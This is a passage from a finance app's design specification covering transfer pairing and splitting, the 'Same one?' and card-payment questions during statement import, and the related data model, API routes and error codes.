it: once paired, both rows drop out of income and spending.

It works on any two transactions, imported or typed. **For typed and imported rows matching stays
manual.** Nothing suggests, ranks or preselects a partner for them, at import or afterwards. Rows a
bank sync wrote are the exception since 0.8.0: they are paired automatically when the match is
unambiguous and asked about otherwise ([bank-connections.md](bank-connections.md) rule 28c,
[ADR-0082](../adr/0082-synced-transfers-and-card-payments-pair-themselves-when-unambiguous.md)),
through this same action's code. **Amended 2026-12-30:** for a row a bank sync wrote, the action's
list starts with its likely other half, tagged *Same amount* (synced, equal and opposite, another
account, nearest date first); nothing is preselected and the person still confirms. Typed and
imported rows are never ranked and never suggested. Since 0.8.0 a pair into a card from an account that is not a
card in the card's currency is a card payment and settles the card ([money-flow.md](money-flow.md)
"Card items"); its split takes that back, unless more was paid with it since (`409
card-payment-allocated`, reason `paid-since`). Pairs made before 0.8.0 are left as they were and
split as before. An import's pair (rule 13) split by hand now releases its items, where the
database used to refuse the split; undoing that import afterwards skips the split pair.

**What must be true.** Every rule is checked before anything is written, and a refusal writes
nothing. The rules are the pair invariants from ADR-0033 and [transfers.md](transfers.md). This
action adds none of its own.

| Rule | Refused with |
|---|---|
| The caller is `OWNER` or `MEMBER`. Checked before either row is looked up | `403 read-only-role` |
| Both rows belong to the caller's household, each resolved through the scoped ledger lookup | `404 not-found` |
| Neither row is already a transfer leg | `409 transfer-leg-not-separate` |
| The rows are in different accounts | `422 transfer-pair-mismatch`, reason `same-account` |
| The amounts have opposite signs | `422 transfer-pair-mismatch`, reason `same-sign` |
| Same currency: the amounts are equal and opposite (`compareTo`). Different currencies: opposite signs only, and each row keeps its own figure | `422 transfer-pair-mismatch`, reason `amounts-differ` |
| Both rows are at the version the caller read | `409 stale-version` |
| Neither account is archived. An archived account takes no new transfers ([transfers.md](transfers.md)) | `409 account-archived` |

V15's deferred trigger (two rows, two accounts, opposite signs) stays the backstop if the service is
wrong.

**What changes**, in one database transaction:

- Both rows get one new `transfer_group_id`.
- `category_id` is cleared on both, because `ck_transactions_transfer_has_no_category` requires it.
- The payee is cleared on both, because a transfer has no payee (ADR-0033).
- Both rows' versions move forward. The new pair's version is the sum of the two, as for every
  transfer.

Nothing else changes: account, amount, status, `external_id` and `import_batch_id` stay as they
were. Keeping `external_id` means a later overlapping statement still sees each row as an exact
duplicate. Keeping `import_batch_id` is harmless, because undoing an import removes only rows that
are not transfer legs (decision 5). Links from a debt payment or goal contribution to either row
are not touched. **A row logged against an envelope cannot be paired**
(`409 transfer-leg-in-envelope`): a transfer is not spending, and the envelope would go on
counting it. Take it out of the envelope first. **Nor can a row a bill payment links to**
(`409 transfer-leg-pays-bill`): the payment could later move or delete one leg (money-flow.md,
"Linked pairs").

**Undo is a split.** `POST /api/transfers/{id}/split` turns a pair back into two ordinary rows:
`transfer_group_id` is cleared on both, versions move forward, and nothing else changes. It needs the
pair's `version` (`409 stale-version`), and a `VIEWER` is refused. The rows come back **with no
category and no payee**, because pairing cleared them and nothing stored the old values. They land
in "Needs a category". A split works on any transfer, including one made with *Move money*, because
nothing records how a pair was made. Like editing or deleting a transfer, it is allowed when an
account has since been archived.

**Decided: each leg keeps its own date and note.** Imported legs usually clear on different days,
and the bank's date is the true one, so pairing never rewrites it. That needs a change to
transfers, and this slice makes it:
- **Today:** a transfer has one date and one note. `TransferService` writes the same date and note
  to both legs, `GET /api/transfers/{id}` reports the outgoing leg's, and `PATCH` writes both
  fields to both legs even when the patch changes neither. So pairing rows dated 3 and 5 August
  would show 3 August, and the first edit would move the incoming row to 3 August.
- **Change 1:** the transfer response carries `fromDate`/`toDate` and `fromNote`/`toNote`.
- **Change 2:** `PATCH` writes only the fields it is sent, so editing the amount leaves both dates
  alone.
- **Unchanged:** *Move money* still sends one date and one note, written to both legs.
- **Docs:** `transfers.md` is updated in the same change.

ADR-0033 never required a shared date. Rejected: writing one date to both legs, which would make
the ledger disagree with the bank statement the row came from. (Decided 2026-11-25. The owner
accepted the doc's recommendations, and this is the secure, truthful default.)

### 13. Same one or a new one, and card payments (#57, #65, 0.6.0)

Two questions the review now asks, per row, never answered silently (ADR-0059). They replace the
tier-2 checkbox (rule 9) and lift rule 10's "never creates a transfer" for card payments only.

#### #57: "Same one?" for a likely match

- A **likely match** is tier 2 as today: same account, same amount, a date within 3 days, matched
  one to one, closest date first. Each one is asked: *"Looks like the $120.00 to CITI you recorded
  on Nov 3. Same one?"* with three answers:
  - **Same one**: nothing new is written. The recorded row **adopts** the bank's line: it takes the
    bank's `external_id` (so the next import of that statement treats it as a tier-1 duplicate),
    becomes `CLEARED`, takes the bank's **date** and, only when it has no payee, the bank's **payee
    text**. Its category, note, envelope, bill, debt-payment, goal and card links all stay. The date
    is **kept** when the row is a transfer leg, a paid or part-paid card item, or a card payment
    allocated to items (moving it would break what those rules protect); the response says so.
    It is also kept when a metal entry or an asset sale records the row; undo still returns a date an
    earlier import moved. File import's *Same one* moves only the row's date, while a bank question
    ([bank-connections.md](bank-connections.md) rule 28b) also moves the plan item's date.
  - **New one**: imported as a new row, as an included tier-2 row is today.
  - **Skip**: not imported (today's default).
- An unanswered likely match is **skipped**, exactly as today, so an older client that knows only
  `suspectedDuplicates`/`overrides` keeps working: `INCLUDE` means **New one** for every row.
- The transaction a row may adopt is **re-derived on commit** from the server's own match; the
  client sends only the row number and the answer, never a transaction id. A row whose match has
  changed since the preview is refused by the digest (`409 import-preview-stale`).
- **Undo** of the import restores each adopted row exactly: its previous date, payee, status and no
  `external_id`. Nothing else about it changes.
- **Not yet: a changed amount.** A bank sync also asks about a row whose amount differs by up to
  25% within 5 days when the payee matches ([bank-connections.md](bank-connections.md) rule 22a,
  #166). File import does not: its likely match is in the preview digest and adoption, and undo
  would have to restore an amount, so sharing it is not a small change. Follow-up.

#### #65: card payments in a statement

- A **card payment** row is an outgoing row in a **non-card** account whose payee or note text
  names a card. It is recognised, in this order:
  1. a **card payment rule** the household saved (below) matching the row's payee text;
  2. the text contains an open card's **last four** digits (`accounts.last_four`), as a whole word;
  3. the text contains a known card-payment phrase (`EPAYMENT`, `AUTOPAY`, `CARD PMT`, `CRCARDPMT`,
     `PAYMENT THANK YOU`, `CREDIT CARD`, and an issuer word: `AMEX`, `AMERICAN EXPRESS`, `CHASE`,
     `CITI`, `DISCOVER`, `CAPITAL ONE`, `BARCLAYCARD`, `SYNCHRONY`, `WELLS FARGO CARD`, `US BANK`)
     **and** the household has an open card in the row's currency. An issuer word that also
     appears in exactly one open card's **name** suggests that card.
- The review shows each one as *"Card payment, $300.00 on Nov 3: which card?"*:
  - **One card** when rule 1 or 2 gives one, or rule 3's issuer word names exactly one card. It is
    shown **pre-selected**, never applied unseen; the person can change it.
  - **Choose** otherwise: the household's open cards in the row's currency, **Split across cards**,
    and **Not a card payment** (import as an ordinary row, as today).
  - **Split across cards**: an amount per card (2–5 cards) that must add up to the row exactly.
- **Already on the card's own statement:** when the chosen card already has an incoming row of
  the same amount within 3 days that is not a transfer leg (the card's statement was imported
  first, or the payment was typed), the two are **paired** into one transfer (rule 12's pairing)
  instead of writing a new card row. A split never pairs.
- Otherwise committing writes what **Pay a card** writes (`money-flow.md`, "Pay a card"): one
  transfer per card from the statement's account, paying that card's unpaid items oldest first,
  with the same effects on a manual debt and the card's bill. A split shares a
  `card_payment_groups` row, which stores the bank line's `external_id`, so re-importing the
  statement finds it (tier 1 checks groups as well as rows).
- **The card's own statement:** an incoming row on a card that matches an outgoing row of the
  same amount within 3 days in another account (not a leg) is offered as **"Payment from <account>
  on Nov 3: same payment?"** and paired on **Yes**. Without a match it imports as today.
- **Remembered:** choosing a card for a row saves a **card payment rule**: the row's payee text
  with digit runs of 5 or more and punctuation removed, upper-cased, mapped to that card. A rule is
  only ever a pre-selection. Rules are listed and removable on the card's page. A split or **Not a
  card payment** saves nothing.
- Undo of the import deletes the transfers it wrote (as Pay a card's undo, with its effects) and
  splits the pairs it made back into rows; pairs and adoptions are recorded per batch so undo knows.

#### Request (commit), only grows

`answers: [{row, sameOne: "SAME" | "NEW" | "SKIP"}]` and `cardPayments: [{row, kind: "CARD" |
"SPLIT" | "NOT_CARD" | "PAIR", cardAccountId?, parts?: [{cardAccountId, amount}]}]`. Every row
named must be one the preview offered that question for; an id must be one of the cards the
preview listed for that row, resolved through the household. Preview rows add `likelyMatch`
(`transactionId`, `date`, `payeeName`, `amount`, `adoptable: {date: boolean}`) and `cardPayment`
(`suggested: accountId | null`, `why: RULE | LAST_FOUR | ISSUER`, `cards: [...]`, `pairWith:
{transactionId, date} | null`).

#### Data (`V52`, additive)

- `import_card_rules`: `id`, `household_id`, `pattern text` (≤ 200), `card_account_id`, `created_at`;
  unique `(household_id, pattern)`; composite foreign keys; a cap of 500 per household.
- `import_adoptions`: `batch_id`, `transaction_id`, `previous_date`, `previous_payee_id`,
  `previous_status`, household-scoped; undo reads it.
- `import_pairs`: `batch_id`, `transfer_group_id`, household-scoped; undo splits them.
- `card_payment_groups.external_id` (nullable, unique per household and account) and
  `import_batch_id` on the transfers an import writes.

#### Security

- Every id resolves through the household; a `VIEWER` is refused before parsing (as today).
- The adopted row and every card are locked (cards in id order, then rows in id order) inside the
  commit transaction; pairing keeps rule 12's guards (envelope, bill, versions).
- No new data leaves the parser: last-four matching uses `accounts.last_four`, which is already
  stored; rules store normalised payee text, which is already stored as payees.

#### As built (backend, #57 #65)

What the server does, and the choices made where the spec left room. Web and phone are separate
changes; the shapes below are what they build against.

**Wire shapes (all additive).**

- **Preview.** Each `attention` row of a suspected duplicate gains `likelyMatch`:
  `{transactionId, date, payeeName, amount, adoptable: {date, payee}, sameOffered}`. `adoptable.date` is false
  when the date would be kept (below); `adoptable.payee` is true when the bank's payee text would be
  taken (the recorded row has no payee and is not a transfer leg). The response gains
  `cardPayments: [{row, date, amount, payeeName, cardPayment}]` (at most 500, with
  `cardPaymentsTruncated`) listing every row that is asked a card question, new rows included, which
  `attention` and the 20-row `sample` do not hold. `cardPayment` is `{side, suggested, why, cards,
  pairWith}`:
  - `side: "BANK"` is an outgoing line in a non-card account. `cards` lists every open card in the
    row's currency as `{accountId, name, lastFour, pairWith}`, where `pairWith` is
    `{transactionId, date, accountId, accountName}` for that card's own matching incoming row, or
    null. `suggested` is the pre-selected card or null, `why` is `RULE`, `LAST_FOUR` or `ISSUER`.
  - `side: "CARD"` is an incoming line on a card that matches another account's outgoing row:
    `cards` is empty, `suggested` and `why` are null and `pairWith` is the other account's row.
- **Commit.** `answers: [{row, sameOne}]` and `cardPayments: [{row, kind, cardAccountId?, parts?}]`
  as specified. `row` is the preview's `row` number (for CSV the first data row after a one-line
  header is 2). `PAIR` on a `BANK` line names `cardAccountId` and needs that card's `pairWith`;
  `PAIR` on a `CARD` line names nothing; `NOT_CARD` names nothing. `parts[].amount` is a decimal
  string (`^\d{1,15}(\.\d{1,4})?$`); lists are capped at 10,000 and `parts` at 5.
- **Batch** (`GET /api/imports`, `POST /api/imports`) gains `adopted` (rows that adopted a line) and
  `cardPayments` (card transfers written plus pairs made). An adopted row counts in `duplicate`; a
  card transfer or pair counts in `imported`.

**Recognition** (`CardPaymentText`, `ImportCardMatcher`). Text is the payee and note, upper-cased,
punctuation turned into spaces, so a word is only found when it is not inside a longer run of
letters or digits (a last four of `1234` is not found in `991234`, `12345` or `A1234B`). Rule 3 reads
the brief literally: **a phrase and an issuer word must both be present** (`AUTOPAY` alone, or `AMEX
GROCERY` alone, asks nothing). `AMEX` and `AMERICAN EXPRESS` are one issuer, so a card named either
way is the one an `AMEX` line suggests. A card in another currency, or archived, is never offered.
A last four shared by two cards, or an issuer naming none or two, asks without suggesting.
Recognition applies to new rows and to likely matches (a card answer on a likely match counts only
if that row is written as New one).

**Who may be adopted.** `likelyMatch.sameOffered` is false when the recorded row already carries
a bank identity (`external_id`) or was written by an import (`import_batch_id`): it is a statement
line of its own and never adopts another. Such a row stays a suspected duplicate asking only
*New one* or *Skip*; a `SAME` answer for it is `400` (`answers`). `sameOffered` is in the digest, so
a row that gained an identity since the preview is `409 import-preview-stale`.

**Same one.** Adoption sets the bank's `external_id` with a bulk update (the column is never updated
through the entity), takes `CLEARED` from `PENDING` (a `RECONCILED` row stays), and takes the bank's
date and payee as specified. **The date is also kept for a row logged against an envelope** (moving
it could move the entry into a month with no copy of its envelope) **and for a reconciled row**, in
addition to the cases in the rule; the preview says so in `adoptable.date`. The payee is never taken
by a transfer leg (`ck_transactions_transfer_has_no_payee`). The adopted row is not given the
batch's id, so undoing the import can never delete it. `import_adoptions` stores what the row was
and what the import set; **undo restores only what the import set** (a date, payee or status
somebody changed since is left alone) and removes the identity. **The date is restored only when the
row is still date-adoptable** (read under the row's lock): a row an envelope entry, a transfer, a
paid card item or a reconciled period holds since keeps its date, so undo never moves a date around
what keeps those in step. A row answered Same one counts in
`duplicate`.

**Card payments.**
- `CARD` and `SPLIT` go through `CardPaymentService.pay`, so items, the debt payment and the bill
  are Pay a card's. The transfer's legs carry `import_batch_id`; the bank line's `external_id` is on
  the first leaving leg (so `ux_transactions_household_external_id` covers a split too), and a split
  also stores it on `card_payment_groups.external_id` (unique per household and account).
- `PAIR` writes the line as an ordinary row (with its `external_id` and batch), then pairs it with
  the card's row through `TransferService.pair`, so rule 12's guards (envelope, bill, versions,
  archived accounts) apply. **After pairing the end state is a Pay a card payment's:** the card leg
  pays the card's unpaid items oldest first (`CardService.payItemsOldestFirst`, the allocation
  Pay a card uses) and the debt payment and bill follow through `CardPaymentEffects.apply`, dated
  on the card leg. Each leg keeps its own date. The pair is recorded in `import_pairs`, and the allocations it made in
  `import_pair_allocations`. **Undo deletes only those**; if the payment holds any other allocation
  (a person paid more items with it since) undo is refused with `409 import-undo-blocked` and
  nothing is undone. Undo releases the items (a payment that paid items cannot be split), splits the pair (which takes back
  the debt payment and the bill) and then removes the bank row with the batch's other rows.
- Pairing candidates are rows pairing would accept: not a transfer leg, not in an envelope, not
  paying a bill, in an open account in the same currency. On a `CARD` line they must also be in a
  non-card account (a card's own spending is not a payment).
- Matching is one to one, closest date first, within 3 days, per card.
- A rule is saved for `CARD` and for a bank-side `PAIR`, upserted by pattern (choosing another card
  moves the rule). Nothing is saved without payee text, for `SPLIT`, for `NOT_CARD`, or once the
  household has 500 rules (the commit is never refused for a convenience).

**Digest.** Each row's line carries what it was asked: the likely match's id, date and `adoptable`
flags, and the card question's side, why, suggestion, and each card's `pairWith`. A row asked
nothing digests as before. A new card, an archived one, a changed pairing candidate or a deleted
likely match all make the preview stale.

**Locks, in one order inside the commit transaction.** The **import account first, always** (two
commits of one statement queue there, so the second finds the line written and is stale, and a
`SPLIT` racing a `NOT_CARD` writes the line once), then the cards the answers name, in id order,
each lock taken once, resolved through the household (another
household's is `404`); then the digest check; then the adopted and pair-partner rows, in id order,
re-read under the lock (a row that no longer matches what the preview showed is
`409 import-preview-stale`). Pay a card, pairing and undo lock cards before rows too, so the race in
the tests queues rather than deadlocks and pays no item twice. The limits and admission gates
(role, rate limit, concurrency slot before parsing) are unchanged.

**Undo and retry lock the batch.** The first step of an undo, and of the commit-retry path that
finds a batch by its digest, takes the `import_batches` row `FOR UPDATE`, so the two queue.

**Pairing re-check.** Under the partner row's lock the commit also checks its date equals the
`pairWith.date` the digest covered; a row moved meanwhile is `409 import-preview-stale`.

**Undo order** (`ImportUndoEffects`): batch locked; cards locked in id order; the transfers the import wrote
(both legs carry the batch) are deleted as Pay a card's undo deletes them; the pairs are split;
adoptions restored; then the batch's removable rows and the batch. A transfer or pair somebody has
already deleted or split is skipped.

**Migration `V52`** is additive: four new tables, a unique constraint on `card_item_payments (id, household_id)` and `card_payment_groups.external_id`; nothing
is backfilled and an older release never reads them. `ImportCardsUpgradeIT` upgrades demo-shaped
data across it. A phone a release behind sends no `answers` or `cardPayments` and gets exactly the
old behaviour; a new phone build may rely on the new fields only once the server has them.


#### As built (web, #57 #65)

- **Likely match** (`likelyMatch` on a suspected row): the statement line and the recorded row it
  resembles, then **Same one / New one / Skip**, Skip chosen. Without `sameOffered` only New one and
  Skip are shown. Every likely match is sent in `answers` (Skip included), and such a row is never
  also an `overrides` entry. Rows without `likelyMatch` keep the older checkbox and
  `suspectedDuplicates`.
- **Card questions** (`cardPayments[]`) sit above "Needs a look". A suggestion is pre-selected and
  marked "suggested". With none, nothing is selected and **the commit waits** ("Answer N more").
  Choices: each offered card, **Split across cards**, **Not a card payment**. A split is 2 to 5
  different cards with decimal-string amounts; the live "Left to assign" is exact (`core/money`) and
  the commit waits until the parts sum to the row. When the chosen card has its own matching row
  (`pairWith`), "Same payment as the one on <card> on <date>" is ticked by default and sends `PAIR`
  with the card; unticking sends `CARD`. On a card's own statement the row asks "same payment?",
  default Not the same (nothing sent); Yes sends `PAIR`. A card question on a likely match is only
  asked, and only sent, once that row is answered New one.
- `cardPaymentsTruncated` shows a short notice. The done card adds "N matched rows you'd already
  recorded" and "N card payments recorded" when `adopted` / `cardPayments` are above zero.
- **Undo** `409 import-undo-blocked` shows its own sentence; the import stays.
- **Card page, Import rules**: `GET /api/accounts/{id}/import-card-rules`, each with Remove
  (`DELETE`), hidden for a `VIEWER`, with an empty state. If the list cannot be read (older server)
  the section is hidden and the page still loads.

#### As built (phone, #57 #65)

The web's behaviour, on iOS and Android (`mobile/lib/features/import/`), against the same wire
shapes. Only the differences and the choices the spec left open are listed.

- **Same wording, same rules.** Every string is the web's key (`import.same.*`, `import.card.*`,
  `import.cards.*`, `card.rules.*`, `import.undoBlocked`, `import.doneAdopted`,
  `import.doneCardPayments`) carried over by `tools/mobile-l10n.sh`; the phone adds none.
  `domain/import_answers.dart` is `import-answers.ts` line for line: `answersFor`,
  `activeCardRows`, `effectiveChoices`, `splitSummary`, `unresolvedCount`, `cardPaymentsFor`.
- **Money is never a `double`.** Row amounts are `Money` from the wire string. The split's parts
  stay the strings the person typed (trimmed, sent as typed) and "Left to assign" is `Decimal`
  arithmetic, so `0.1 + 0.2` against `0.30` is exact. A part must match
  `^\d{1,15}(\.\d{1,4})?$` and be above zero, the cards must differ, and there are 2 to 5 parts;
  the confirm button stays off until the sum is exact, and `_commit` re-checks.
- **Older server.** Every new field is optional when parsing (`likelyMatch`, `sameOffered`,
  `cardPayments`, `cardPaymentsTruncated`, `adopted`, `cardPayments` on the batch): such a preview
  asks nothing, shows the tick-box for suspected rows, and sends the request it always sent.
  `answers` and `cardPayments` are sent only when non-empty. A likely match is never also in
  `overrides`.
- **Phone layout.** Each question is a framed block of radio tiles (48 dp, wraps at large text),
  the split is a card dropdown and a decimal keypad field per part, and the pairing is a checkbox
  tile. Card questions sit above "Needs a look", as on the web. The state lives in the import
  screen (`_answers`, `_cardOverrides`, `_cardCleared`), is cleared by every new preview, and the
  question widgets (`import_questions_view.dart`) only report choices.
- **Undo blocked.** `409 import-undo-blocked` shows the web's sentence under the Undo (the done
  card, or Recent imports) and leaves the import as it was.
- **Card page, Import rules.** `ImportCardRulesResource` reads
  `GET /api/accounts/{id}/import-card-rules` through the encrypted cache; Remove is
  `DELETE .../{ruleId}` through `ImportsWriter` (online only, never queued). The section is absent
  while there is no data (loading, or an older server's `404`), so the page loads either way; a
  viewer sees the list and no Remove. The pattern is laid out in its own text direction.
- **Tests.** The recordings of `import.generated.json` are the older protocol's (its commits carry
  `overrides`, its previews no card question), so the new previews and the commit are answered by
  hand in `test/support/import_questions_shape.dart` and the card rules by `FixtureServer.cardRules`;
  the older-server test sends the recorded commit unchanged and matches it exactly.
- **Upgrade order.** A new phone build may rely on the new fields only once the
  server has them; on an older server it simply shows no question.


## Data model

Migration `V<next>__file_import.sql`. The number is whatever is free when this is implemented:
V17 is the latest today, and other slices are in flight.

### `import_batches`: one row per committed import

| Column | Type | Notes |
|---|---|---|
| `id` | `uuid` | PK |
| `household_id` | `uuid` | `NOT NULL`, FK → `households ON DELETE CASCADE` |
| `account_id` | `uuid` | `NOT NULL`. **Composite** FK `(account_id, household_id)` → `accounts (id, household_id)` `ON DELETE CASCADE`, so a batch can never name another household's account. It cascades because an account can only be deleted once it is empty, and a batch is metadata |
| `imported_by` | `uuid` | nullable, FK → `users ON DELETE SET NULL`. Who did it (repudiation) |
| `format` | `text` | `CHECK (format IN ('CSV','OFX','QIF'))` |
| `imported_count`, `duplicate_count`, `excluded_count`, `unreadable_count`, `zero_count` | `integer` | `NOT NULL`, `CHECK (... >= 0)` |
| `preview_digest` | `text` | `NOT NULL`, `CHECK (preview_digest ~ '^[0-9a-f]{64}$')`. `UNIQUE (household_id, preview_digest)` makes commit idempotent |
| `created_at` | `timestamptz` | `NOT NULL DEFAULT now()` |

`UNIQUE (id, household_id)` exists as a composite FK target. **No file name** (decision 4),
**no file hash, no statement balance, no account number.**

### `transactions.import_batch_id`

A nullable `uuid` with composite FK `(import_batch_id, household_id)` →
`import_batches (id, household_id)` `ON DELETE SET NULL (import_batch_id)`, using the PostgreSQL 15+
column-list form that `V12` established for `category_id`. It has its own index, because
`SchemaMigrationIT.everyForeignKeyIsIndexed` requires one. It is provenance ("imported" rather than
"typed", the same principle as envelope entries' `MANUAL`/`SYNCED`) and it is the handle for undo
(decision 5). `external_id` stays as it is.

### `import_mappings`: one saved CSV mapping per account

| Column | Type | Notes |
|---|---|---|
| `id` | `uuid` | PK |
| `household_id` | `uuid` | `NOT NULL`, FK → `households ON DELETE CASCADE` |
| `account_id` | `uuid` | `NOT NULL`, `UNIQUE`, composite FK → `accounts (id, household_id)` `ON DELETE CASCADE` |
| `delimiter`, `charset`, `date_format`, `decimal_separator`, `grouping_separator` | `text` | each with a `CHECK` against the same allowlist the API uses |
| `header_row` | `smallint` | `CHECK (header_row BETWEEN 0 AND 20)`. Map it with `@JdbcTypeCode(SqlTypes.SMALLINT)` (see gotchas) |
| `invert_sign` | `boolean` | `NOT NULL DEFAULT false` |
| `columns` | `jsonb` | role → column index, plus the header labels it was made against. `CHECK (octet_length(columns::text) <= 4096)`. Validated by the application |
| `created_at`, `updated_at`, `version` | | as everywhere else |

A mapping holds **settings and the bank's column labels, never a cell value.**

No new database grants are needed: `V10`'s default privileges cover new tables (ADR-0030). Extend
`ApplicationRoleRestrictionsIT` to insert into all three, because it already lags for the
transactions tables ([transactions.md](transactions.md), Known gaps).

No staging table, and no table holding file content, by design (rules 1 and 11).

Pairing (rule 12) needs no schema change. It writes `transfer_group_id`, which V12 created and V15
constrained.

## API

All routes are authenticated and household-scoped from the caller's verified membership. Every
non-`GET` needs `OWNER` or `MEMBER` and, on the session transport, a CSRF token. **The role is
checked before the account is looked up and before the file is decoded**, so a `VIEWER` gets `403`
and not a `404`, and a refused caller costs no parsing (the ordering is from
[accounts.md](accounts.md)).

| Method | Path | Purpose | Auth |
|---|---|---|---|
| `POST` | `/api/imports/preview` | Parse and classify. **Writes nothing** | `OWNER` / `MEMBER` |
| `POST` | `/api/imports` | Re-parse, verify the digest, write the batch and its rows atomically. `201` + `Location: /api/imports/{id}`; `200` with the existing batch on a retried commit | `OWNER` / `MEMBER` |
| `GET` | `/api/imports?accountId=` | Import history, newest first, paginated | any member |
| `GET` | `/api/imports/{id}` | One batch | any member |
| `DELETE` | `/api/imports/{id}` | Undo (decision 5). Removes the batch's rows that are not transfer legs, in one transaction; since #57/#65 it also deletes the card transfers the import wrote, splits the pairs it made and restores the rows it adopted (rule 13). `204` | `OWNER` / `MEMBER` |
| `GET` | `/api/accounts/{id}/import-card-rules` | The card payment rules saved for this card (rule 13), paginated. `404` if the account is not a card | any member |
| `DELETE` | `/api/accounts/{id}/import-card-rules/{ruleId}` | Forget one. `204`; `404` for a rule of another card or household | `OWNER` / `MEMBER` |
| `GET` | `/api/accounts/{id}/import-mapping` | The saved CSV mapping, `404` if none | any member |
| `PUT` | `/api/accounts/{id}/import-mapping` | Save or replace it. Requires `version` when replacing | `OWNER` / `MEMBER` |
| `DELETE` | `/api/accounts/{id}/import-mapping` | Forget it. `204` | `OWNER` / `MEMBER` |
| `POST` | `/api/transactions/{id}/pair` | Rule 12. `{"withTransactionId": "…", "version": 3, "withVersion": 1}`. Pairs this row with the other into a transfer. `200` with the transfer, in the `GET /api/transfers/{id}` shape | `OWNER` / `MEMBER` |
| `POST` | `/api/transfers/{id}/split` | Rule 12. `{"version": 6}`, the pair's version. Turns the pair back into two ordinary rows. `200` with both rows, in the ledger row shape | `OWNER` / `MEMBER` |

The two pairing routes are a non-CRUD action on a resource, so each is a sub-resource, as
[api-style.md](../guides/api-style.md) asks. They take no file and no amount: every figure stays
where it was.

### Request: `PreviewImportRequest` (commit adds three fields)

```json
{
  "accountId": "…uuid…",
  "format": "CSV",
  "file": "<base64, decoded size ≤ 5 MiB>",
  "options": {
    "charset": "windows-1252",
    "delimiter": ",",
    "headerRow": 1,
    "dateFormat": "dd/MM/uuuu",
    "decimalSeparator": ".",
    "groupingSeparator": ",",
    "invertSign": false,
    "columns": { "0": "DATE", "1": "PAYEE", "3": "AMOUNT" },
    "saveMapping": true
  }
}
```

`CommitImportRequest` adds `"previewDigest": "<64 hex>"`, `"suspectedDuplicates": "EXCLUDE" |
"INCLUDE"`, and `"overrides": [{"row": 17, "include": true}]` (at most the row cap, and only for
suspected rows; an override naming an exact-duplicate or unreadable row is
`400 validation-failed`). For OFX, only `charset` (when the preview asked for it) and `invertSign`
apply. QIF also takes `dateFormat`, because QIF dates are as ambiguous as CSV's. The rest of
`options` is CSV only, and sending it for another format is `400 validation-failed`.
**No `fileName` field** (decision 4). An unknown
property is refused, as everywhere (`FAIL_ON_UNKNOWN_PROPERTIES`).

Why JSON and base64 rather than a multipart upload or a raw body:

| Option | Why not |
|---|---|
| `multipart/form-data` | Spools the file to the temp directory by default (rule 11). It adds a second request parser with its own limits (part count, header size) to configure and keep configured. It is the conventional choice, which is why it is listed. Revisit only if the 5 MiB cap is ever raised far enough that base64's overhead matters |
| Raw `application/octet-stream` body, options in query parameters | The CSV options do not fit a query string, and a second request for options brings back server-side state. The body would also have no DTO, so non-negotiable #5 (Bean Validation on every request DTO) would need an exception |
| **JSON with a base64 `file` field** (chosen) | One input path that is already hardened: Jackson's strictness, `ApiExceptionHandler`, `@Valid` on `options`. Nothing touches disk. Costs about 33% more bytes on the wire, and transient heap of roughly 3–4× the file size while decoding, which is bounded by the cap |

Two things this choice makes mandatory. (1) **`PreviewImportRequest.toString` prints the file's
length, never its content**, because Spring MVC logs the deserialised body at `DEBUG` (see
gotchas). `SecretsAreNotPrintableTest` only covers components named like secrets, so this needs its
own assertion. (2) The base64 field gets **no `@Size` or `@Pattern`.** A constraint violation puts
the rejected value into `ExceptionHandlerExceptionResolver`'s log line, and a regex over 7 MB is its
own cost. The size is enforced on the body (rule 3), and decoding uses the strict
`Base64.getDecoder()`. Jackson's `StreamReadConstraints.maxStringLength` must be checked against the
chosen cap, because if it is lower, every large import fails as `malformed-request`.

### Response: preview

```json
{
  "previewDigest": "…64 hex…",
  "account": { "id": "…", "name": "Northbank", "lastFour": "4412", "currency": "USD" },
  "format": "OFX",
  "charset": "windows-1252",
  "charsetSource": "DECLARED",
  "statement": { "from": "2026-08-01", "to": "2026-08-31",
                 "bankClosingBalance": "1234.5600", "accountHint": "MATCHES" },
  "counts": { "read": 415, "new": 409, "duplicate": 3, "suspected": 2, "unreadable": 1, "zero": 0 },
  "totals": { "moneyIn": "3200.0000", "moneyOut": "-2871.4400", "currency": "USD" },
  "balanceAfter": "1234.5600",
  "attention": [
    { "row": 17, "kind": "SUSPECTED_DUPLICATE", "date": "2026-08-03", "amount": "-3.5000",
      "payeeName": "BLUE BOTTLE", "resembles": { "transactionId": "…", "date": "2026-08-02" } },
    { "row": 88, "kind": "UNREADABLE", "code": "row-date-unreadable", "column": 0, "text": "31/02/2026" }
  ],
  "attentionTruncated": false,
  "sample": [ "the first 20 new rows, in the ledger row shape" ],
  "csv": { "columnCount": 4, "headerLabels": ["Date", "Description", "Ref", "Amount"],
           "firstRecords": [["…"]], "suggested": { "…": "…" },
           "mappingMatchesSaved": true }
}
```

- `accountHint` is `MATCHES`, `DIFFERS` or `UNKNOWN`. It is computed in memory from the file's
  `ACCTID` and the account's `lastFour`. **No digits from the file are returned.**
- `bankClosingBalance` is the file's `LEDGERBAL`, returned to the person who uploaded it and never
  stored. `null` for CSV and QIF.
- `attention` holds every unreadable row, every suspected duplicate and every exact duplicate, up to
  **500**. Beyond that `attentionTruncated` is `true`. That many problems almost always means a
  wrong mapping, and the screen says so.
- **This is a bounded exception to "every collection is paginated"**
  ([api-style.md](../guides/api-style.md#collections)). The preview is the result of an action on
  one upload, not a stored collection. It is bounded by the row cap and the attention cap, and
  paging it would need the server-side state rule 1 avoids.
- `text` on an unreadable row is the offending cell cut to 64 characters, so the person can find it
  in their file. It is their own data, returned to them over TLS with `Cache-Control: no-store`. It
  is **never logged**.

### Error codes (new ones in bold)

| Code | Status | When |
|---|---|---|
| **`import-file-too-large`** | 413 | Over the size cap at any of the three layers |
| **`import-file-empty`** | 400 | Nothing to read |
| **`import-file-malformed`** | 400 | Structural refusal. `params.reason` comes from a fixed list: `dtd`, `binary`, `header`, `line-too-long`, `too-many-columns`, `too-deep`, `too-many-elements`, `element-too-long`, `encrypted`, `compressed`, `not-a-statement`, `unclosed-quote`. **Never free text from a parser exception** |
| **`import-format-mismatch`** | 400 | Declared format is not what the bytes are |
| **`import-encoding-unsupported`** | 422 | Declared or chosen charset not in the allowlist |
| **`import-multiple-accounts`** | 422 | More than one statement in the file |
| **`import-currency-mismatch`** | 422 | `CURDEF` is not the account's currency |
| **`import-too-many-rows`** | 422 | Line or record cap |
| **`import-file-too-complex`** | 422 | Parse deadline |
| **`import-preview-stale`** | 409 | Commit's digest differs from the preview's, or a concurrent commit won the unique index |
| `account-archived` | 409 | As in transactions. Also refuses pairing a row in an archived account (rule 12) |
